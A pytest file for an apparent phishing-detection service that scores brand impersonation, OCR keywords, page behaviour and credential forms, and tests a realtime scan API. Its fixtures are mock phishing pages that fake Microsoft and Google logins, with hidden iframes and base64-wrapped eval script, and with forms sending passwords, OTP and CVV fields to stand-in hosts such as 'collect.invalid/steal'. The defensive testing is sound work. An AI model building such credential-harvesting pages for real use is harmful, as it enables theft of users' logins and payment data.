"""Tests for Sprint 3 multi-modal AI threat intelligence, brand/OCR/behavior fusion, and dashboard APIs."""

import base64
from io import BytesIO
from typing import Any

from fastapi.testclient import TestClient
from PIL import Image, ImageDraw
import pytest

from app.api.dependencies.prediction import (
    get_realtime_monitor_service,
    get_scan_result_cache,
)
from app.api.routes.realtime import get_realtime_scan_service
from app.core.rate_limit import rate_limiter
from app.core.settings import get_settings
from app.feature_extraction.dom_features import DOMFeatureExtractor
from app.feature_extraction.url_features import URLFeatureExtractor
from app.main import app
from app.ml.decision_fusion import DecisionFusionEngine
from app.ml.feature_fusion import EMBEDDING_SIZE, FeatureFusion
from app.ml.prediction_result import PredictionResult
from app.services.behavior_analyzer import BehaviorAndCredentialAnalyzer
from app.services.brand_detector import BRAND_PROFILES, BrandImpersonationDetector
from app.services.ocr_service import OcrService
from app.services.realtime_monitor import RealtimeMonitorService
from app.services.realtime_service import RealtimeScanService
from app.services.scan_cache import ScanResultCache


def _login_png_bytes() -> bytes:
    img = Image.new("RGB", (320, 160), color=(248, 250, 252))
    draw = ImageDraw.Draw(img)
    draw.rectangle((0, 0, 320, 36), fill=(0, 103, 184))
    draw.text((16, 12), "Microsoft Security Verify Account", fill=(255, 255, 255))
    buf = BytesIO()
    img.save(buf, format="PNG")
    return buf.getvalue()


def test_brand_impersonation_ocr_behavior_and_fusion_scoring() -> None:
    png = _login_png_bytes()
    ocr = OcrService().extract_text(
        png,
        "<html><head><title>Microsoft Security — Verify your account</title></head>"
        "<body><h1>Microsoft Security</h1><p>Verify your account and enter password</p>"
        "<form action='https://collect.invalid/steal'>"
        "<input type='email' name='email'/><input type='password' name='password'/>"
        "<input type='text' name='otp' placeholder='OTP'/></form>"
        "<iframe style='display:none' src='https://x.invalid'></iframe>"
        "<script>eval(atob('YWxlcnQoMSk='));document.addEventListener('keypress',()=>{});</script>"
        "</body></html>",
    )
    assert "Verify your account" in ocr.detected_keywords
    assert "Enter password prompt" in ocr.detected_keywords

    class _MockClipVisual:
        def compute_prompt_similarities(
            self,
            _embedding: list[float],
            prompts: tuple[str, ...],
        ) -> list[float]:
            # Give Microsoft prompt highest cosine similarity
            ms_idx = next(
                idx for idx, profile in enumerate(BRAND_PROFILES) if profile.name == "Microsoft"
            )
            return [0.34 if idx == ms_idx else 0.14 for idx in range(len(prompts))]

    detector = BrandImpersonationDetector(visual_extractor=_MockClipVisual())  # type: ignore[arg-type]
    fake_brand = detector.analyze(
        url="https://login-ms-security.xyz/auth",
        title="Microsoft Security",
        ocr_text=ocr.extracted_text,
        visual_embedding=[0.05] * EMBEDDING_SIZE,
        has_credential_form=True,
    )
    assert fake_brand.detected_brand == "Microsoft"
    assert fake_brand.domain_matches_brand is False
    assert fake_brand.impersonation_detected is True
    assert fake_brand.visual_similarity_score >= 0.50
    assert fake_brand.brand_score >= 0.70

    # Same Microsoft branding on genuine microsoft.com is NOT flagged as impersonation.
    real_brand = detector.analyze(
        url="https://account.microsoft.com/profile",
        title="Microsoft account",
        ocr_text=ocr.extracted_text,
        visual_embedding=[0.05] * EMBEDDING_SIZE,
        has_credential_form=True,
    )
    assert real_brand.detected_brand == "Microsoft"
    assert real_brand.domain_matches_brand is True
    assert real_brand.impersonation_detected is False
    assert real_brand.brand_score == 0.0

    html_attack = (
        "<html><body><form action='https://collect.invalid/steal'>"
        "<input type='password' name='pwd'/><input type='text' name='cvv'/></form>"
        "<iframe style='display:none'></iframe>"
        "<script>eval(atob('YWJj'));navigator.clipboard;window.open('https://x.test');</script>"
        "</body></html>"
    )
    dom_features = DOMFeatureExtractor().extract(html_attack, "https://login-ms-security.xyz/auth")
    behavior = BehaviorAndCredentialAnalyzer().analyze(
        html=html_attack,
        url="https://login-ms-security.xyz/auth",
        dom_features=dom_features,
    )
    assert behavior.behavior_score >= 0.45
    assert behavior.credential_score >= 0.65
    assert behavior.has_hidden_iframe is True
    assert behavior.has_obfuscated_js is True

    decision = DecisionFusionEngine().fuse(
        xgb_phishing_probability=0.25,
        xgb_confidence=0.75,
        url_features=URLFeatureExtractor().extract("https://login-ms-security.xyz/auth"),
        contributions=[],
        brand_result=fake_brand,
        behavior_result=behavior,
        ocr_result=ocr,
        telemetry_severity="critical",
        telemetry_alerts=["Dynamic credential/payment form injected (password, cvv)"],
    )
    assert decision.verdict == "phishing"
    assert decision.threat_level == "critical"
    assert decision.final_risk_score >= 0.85
    assert any("Microsoft" in reason for reason in decision.explainable_reasons)


def test_sprint3_realtime_fusion_endpoint_and_rich_timeline_snapshot(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setenv("RATE_LIMIT_ENABLED", "false")
    get_settings.cache_clear()
    rate_limiter.reset()

    cache = ScanResultCache(max_entries=32, ttl_seconds=60.0, throttle_seconds=0.0)
    monitor = RealtimeMonitorService()

    class _MockVisual:
        def extract_from_bytes(self, _image_bytes: bytes) -> dict[str, Any]:
            return {
                "embedding": [0.02] * EMBEDDING_SIZE,
                "embedding_size": EMBEDDING_SIZE,
                "model": "ViT-B-32",
                "image_loaded": True,
            }

        def compute_prompt_similarities(
            self,
            _embedding: list[float],
            prompts: tuple[str, ...],
        ) -> list[float]:
            google_idx = next(
                idx for idx, profile in enumerate(BRAND_PROFILES) if profile.name == "Google"
            )
            return [0.35 if idx == google_idx else 0.14 for idx in range(len(prompts))]

    class _MockPredictor:
        def predict(self, fused: Any) -> PredictionResult:
            assert len(fused) == 555
            return PredictionResult(
                prediction=0,
                label="legitimate",
                confidence=0.80,
                phishing_probability=0.20,
                legitimate_probability=0.80,
                top_feature_contributions=(
                    {
                        "feature": "url_entropy",
                        "value": 3.8,
                        "shap_value": 0.45,
                        "direction": "toward_phishing",
                    },
                ),
            )

    visual = _MockVisual()
    service = RealtimeScanService(
        url_extractor=URLFeatureExtractor(),
        dom_extractor=DOMFeatureExtractor(),
        visual_extractor=visual,  # type: ignore[arg-type]
        feature_fusion=FeatureFusion(),
        predictor=_MockPredictor(),  # type: ignore[arg-type]
        scan_cache=cache,
        monitor_service=monitor,
        brand_detector=BrandImpersonationDetector(visual_extractor=visual),  # type: ignore[arg-type]
    )

    app.dependency_overrides[get_scan_result_cache] = lambda: cache
    app.dependency_overrides[get_realtime_monitor_service] = lambda: monitor
    app.dependency_overrides[get_realtime_scan_service] = lambda: service

    b64 = base64.b64encode(_login_png_bytes()).decode("ascii")
    try:
        with TestClient(app) as client:
            resp = client.post(
                "/api/v1/realtime/scan",
                json={
                    "url": "https://google-login-security.ru/auth",
                    "html": (
                        "<html><head><title>Google Account — Verify your account</title></head>"
                        "<body><h1>Google Sign In</h1><form action='https://evil.invalid'>"
                        "<input type='password' name='password'/></form>"
                        "<script>eval(atob('YWJj'));</script></body></html>"
                    ),
                    "title": "Google Security",
                    "screenshot": b64,
                    "tab_id": "sprint3-tab",
                    "trigger_reason": "initial_load",
                },
            )
            assert resp.status_code == 200, resp.text
            body = resp.json()
            assert body["detected_brand"] == "Google"
            assert body["brand_impersonation"] is True
            assert body["prediction"] == "phishing"
            assert body["threat_level"] == "critical"
            assert body["risk_score"] >= 0.85
            assert body["score_breakdown"]["brand"] >= 0.70
            assert body["score_breakdown"]["behavior"] > 0.0
            assert body["score_breakdown"]["credential"] >= 0.85
            assert body["latency_ms"] >= 0.0

            tl_resp = client.get("/api/v1/timeline/sprint3-tab")
            assert tl_resp.status_code == 200
            tl = tl_resp.json()
            assert tl["detected_brand"] == "Google"
            assert tl["brand_impersonation"] is True
            assert tl["screenshot_preview"].startswith("data:image/jpeg;base64,")
            event_names = [item["event_type"] for item in tl["events"]]
            assert "Website Opened" in event_names
            assert "Brand = Google" in event_names
            assert "Unknown Domain" in event_names
            assert "Warning Displayed" in event_names
    finally:
        app.dependency_overrides.clear()
        get_settings.cache_clear()
